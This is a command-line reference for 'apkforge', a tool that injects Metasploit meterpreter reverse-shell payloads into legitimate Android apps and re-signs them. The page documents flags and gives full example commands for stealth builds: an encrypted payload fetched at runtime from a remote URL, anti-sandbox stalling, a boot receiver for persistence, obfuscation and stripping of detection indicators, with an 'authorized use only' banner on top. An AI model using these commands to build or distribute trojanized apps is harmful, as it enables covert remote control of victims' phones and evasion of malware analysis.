# CLI Reference

> [!IMPORTANT]
> **For authorized penetration tests and red-team engagements only.** Every command that builds or signs requires `--authorized`; `--dry-run` only prints a plan. See [SECURITY.md](../SECURITY.md).

All commands share the form:

```bash
apkforge <command> [options]
```

Run `apkforge --help` or `apkforge <command> --help` for generated help. This page documents every command and flag in detail.

## Top-level

| Flag | Meaning |
|---|---|
| `--version` | print the version and exit |
| `-h`, `--help` | show help |

## `apkforge doctor`

Check required external tools, with paths and versions.

```
apkforge doctor [--json]
```

| Flag | Meaning |
|---|---|
| `--json` | emit machine-readable JSON |

## `apkforge inject`

The main pipeline: generate a payload, inject it into the target APK, rebuild, sign, and verify.

```
apkforge inject -a APK --lhost HOST [options]
```

### Target and payload

| Flag | Meaning |
|---|---|
| `-a`, `--apk PATH` | input APK to modify |
| `--lhost HOST` | listener IP/hostname (`auto` detects the local IP) |
| `--lport N` | listener port (default `4444`) |
| `--payload NAME` | Metasploit payload (default `android/meterpreter/reverse_tcp`) |
| `--msfvenom-args STR` | extra arguments passed to msfvenom (advanced) |
| `--activity NAME` | override launchable activity (class name) |

Known payloads: `android/meterpreter/reverse_tcp`, `android/meterpreter/reverse_http`, `android/meterpreter/reverse_https`, `android/shell/reverse_tcp`.

### Output and signing

| Flag | Meaning |
|---|---|
| `-o`, `--output PATH` | output APK (default `<apk>-forged.apk`) |
| `--keystore PATH` | signing keystore (default `~/.apkforge/keystore.jks`) |
| `--alias NAME` | keystore alias (default `apkforge`) |
| `--ks-pass PASS` | keystore password (or `APKFORGE_KS_PASS`) |
| `--dex-dir DIR` | target smali dex dir (`smali`, or `smali_classesN` near the 64k limit) |
| `--no-align` | skip zipalign |
| `--cert-cn / --cert-o` | signer identity for an auto-generated keystore |

### Permissions

| Flag | Meaning |
|---|---|
| `--permissions MODE` | `minimal` (INTERNET only, default), `all` (merge every payload permission), or a comma list like `camera,files,mic` |
| `--extra-permissions PERM[,…]` | custom permissions added to the target manifest (full `android.permission.*` names or short names) |

### Control and authorization

| Flag | Meaning |
|---|---|
| `--authorized` | confirm you may test the target (required) |
| `--dry-run` | print the command plan without executing |
| `--interactive` | prompt for missing values (wizard mode) |
| `--run-handler` | launch msfconsole with the generated handler after success |
| `--handler-out PATH` | handler `.rc` output path |
| `--report-out PATH` | JSON report output path |
| `--json` | also print the JSON report |
| `--keep-workdir` | keep the temporary workdir |
| `--workdir PATH` | base directory for the temporary workdir |

### Stealth / encrypted stage

| Flag | Meaning |
|---|---|
| `--stage-mode {inline,encrypted}` | pipeline selection (default `inline`) |
| `--stealth` | preset: `encrypted` + `delay` + `persist` + obfuscate |
| `--stage-url URL` | fetch the payload at runtime (repeatable) |
| `--stage-pin SHA256` | pin the stage server leaf cert (repeatable) |
| `--stage-embed` | also embed the blob when `--stage-url` is set |
| `--stage-key HEX` | 64-hex payload key (default: random per build) |
| `--stage-pass PASS` | derive the key from a passphrase |
| `--stage-out PATH` | write the sealed blob here, for hosting |
| `--anti-sandbox {off,delay,abort}` | behavior on detection (default `delay`) |
| `--sandbox-delay SECONDS` | stall duration for `delay` (default `21600` = 6h) |
| `--sandbox-jitter SECONDS` | random extra stall (default `7200` = 2h) |
| `--sandbox-checks LIST` | `emulator,debugger,hooks,root` (default: all) |
| `--no-obfuscate` | skip R8 renaming (debugging only) |
| `--loader-package PKG` | loader package (default: random) |
| `--process-name NAME` | loader service `android:process` (default: random `:xxxx`) |
| `--no-native-libs` | do not copy `lib/*.so` from the payload |
| `--persist` | add a boot receiver for reboot survival |
| `--payload-class FQN` | class invoked after decryption (default `com.metasploit.stage.Payload`) |
| `--payload-method NAME` | static method on it taking a `Context` (default `start`) |
| `--min-api N` | minSdk for the compiled loader (default `21`) |
| `--strict-ioc` | fail the build if a known payload string survives |

### Examples

```bash
# Inline (legacy)
apkforge inject -a app.apk --lhost 10.0.0.5 --authorized

# Stealth with persistence
apkforge inject -a app.apk --lhost 10.0.0.5 -o out.apk \
  --stealth --persist --authorized

# Fully staged, no payload in the APK
apkforge inject -a app.apk --lhost 10.0.0.5 -o out.apk \
  --stage-mode encrypted --stage-url https://cdn.example.net/upd/v2.bin \
  --stage-pin <sha256> --no-native-libs --authorized

# Preview without building
apkforge inject -a app.apk --lhost 10.0.0.5 --stealth --dry-run
```

## `apkforge rebuild`

Rebuild, align and sign a decoded apktool directory (used by the GUI Workshop).

```
apkforge rebuild -s DIR -o OUTPUT [options]
```

| Flag | Meaning |
|---|---|
| `-s`, `--src DIR` | decoded apktool directory (required) |
| `-o`, `--output PATH` | output APK path (required) |
| `--keystore PATH` | keystore (default: auto-managed) |
| `--alias NAME` | keystore alias |
| `--ks-pass PASS` | password (only for your own keystore) |
| `--cert-cn / --cert-o` | signer identity for a generated keystore |
| `--no-align` | skip zipalign |
| `--authorized` | confirm you may test the target (required) |

## `apkforge sign`

Sign an existing APK with a managed or supplied keystore.

```
apkforge sign -a APK -o OUTPUT [options]
```

| Flag | Meaning |
|---|---|
| `-a`, `--apk PATH` | APK to sign (required) |
| `-o`, `--output PATH` | signed APK output path (required) |
| `--keystore PATH` | keystore (default: auto-managed) |
| `--alias NAME` | keystore alias |
| `--ks-pass PASS` | password (only for your own keystore) |
| `--cert-cn / --cert-o` | signer identity for a generated keystore |
| `--authorized` | confirm you may test the target (required) |

## `apkforge verify`

Run post-build checks on a finished APK.

```
apkforge verify -a APK [options]
```

| Flag | Meaning |
|---|---|
| `-a`, `--apk PATH` | APK to verify (required) |
| `--package NAME` | expected package name |
| `--activity NAME` | expected launchable activity |
| `--ioc STRING` | fail if this string appears in a dex (repeatable) |
| `--json` | machine-readable output |

## `apkforge handler`

Write or launch a matching `msfconsole` resource script.

```
apkforge handler --lhost HOST --lport N [options]
```

| Flag | Meaning |
|---|---|
| `--lhost HOST` | listener host (required) |
| `--lport N` | listener port (required) |
| `--payload NAME` | payload (default `android/meterpreter/reverse_tcp`) |
| `--out PATH` | `.rc` output path (default `handler.rc`) |
| `--run` | launch msfconsole |

## `apkforge stage`

Seal or open an encrypted payload blob.

### `apkforge stage seal`

```
apkforge stage seal -a APK -o OUT [--stage-key HEX | --stage-pass PASS]
```

| Flag | Meaning |
|---|---|
| `-a`, `--apk PATH` | payload APK whose dex will be sealed (required) |
| `-o`, `--out PATH` | blob output path (required) |
| `--stage-key HEX` | 32-byte key as hex (default: random) |
| `--stage-pass PASS` | derive the key from a passphrase |

The key is written to `<out>.key` (mode `0600`).

### `apkforge stage open`

```
apkforge stage open -i BLOB -o OUT [--stage-key HEX | --stage-pass PASS]
```

| Flag | Meaning |
|---|---|
| `-i`, `--in PATH` | blob to decrypt (required) |
| `-o`, `--out PATH` | output dex path (required) |
| `--stage-key HEX` | 32-byte key as hex |
| `--stage-pass PASS` | passphrase (for passphrase-sealed blobs) |

> [!NOTE]
> Passing a raw key to a passphrase-sealed blob (or vice versa) is a typed input error (`exit 4`), not a crash.

## Exit codes

| Code | Meaning |
|---|---|
| `0` | success |
| `1` | unexpected error (use `APKFORGE_DEBUG=1` for a traceback) |
| `2` | no authorization |
| `3` | missing external tool |
| `4` | bad input |
| `5` | payload generation failed |
| `6` | decode/rebuild failed |
| `7` | signing or verification failed |

